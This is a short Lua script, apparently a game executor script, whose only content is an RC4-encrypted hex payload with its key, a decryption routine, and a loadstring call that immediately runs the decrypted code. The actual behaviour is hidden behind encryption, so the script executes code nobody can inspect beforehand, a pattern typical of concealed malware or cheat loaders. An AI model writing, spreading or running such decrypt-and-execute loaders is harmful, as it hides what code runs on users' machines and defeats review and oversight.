--[[ ⚓ El Capitan on top ]]
local k="307202d42cc3efcccd9a662d8af24f80f9e09d4f423334274a3a9ae863b21a5f"
local d="46c73190214481ca74f70ab5d954b84e362d261143fda17b208e16d730e71872710cd6eeccc6dd5a70d965ac176c4d1fc6dd5bb4f82b526818c58948d6e4272f8530aef4b23de4874eb03571bdd806a621e6550836a5ad850371571692530360260d86350b59e593d86b6c3a6d1073905756aa3eacfe198f10483ca99ba8c41f7afa0a24220284344cdde62bad367e4744f1494ee2bf439cc0ad6b40695f29d3ed59982f36903a697634249765101e4a44a38f7ca59ca2c667f77d21469df046ced22aeef35957a4c918103f45091c2f1888ecd131de49fc802f5316af138e7dc1b408be219f93cfa674a24d46d252cc34f616dbde7e102312f4fc4f0d41a6e35245592dc00fc680e148373b9f4443577299cc82dd47ea8f77989e8100f77fe02fe945c906f18c85945957033076d139964caf7df26fe86c2af580a475c4ad211601cf3b470d55f0181cb4fc01b97b77566b8c295d3bc143f43ac37059393dbd443da3f7c55c2e64ed8673302576153269e0c3e7bc0d5434d00ef7552f4dd64db9d7dea3fb136bc7688a9b393e52f476806998ad1c99858f1e7a86d5e155f659187698e214bc0ed44d7c9f7184af985a3bb3de203eb48a09baa8725ad5d79000a33e66ccf79f393fa1c4684a4e7fd30705453544cfb3ceba09e68b14ca0108a9a6f6ced2b08b14e6160761df759c72f981fbac2986c379f56de48911"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
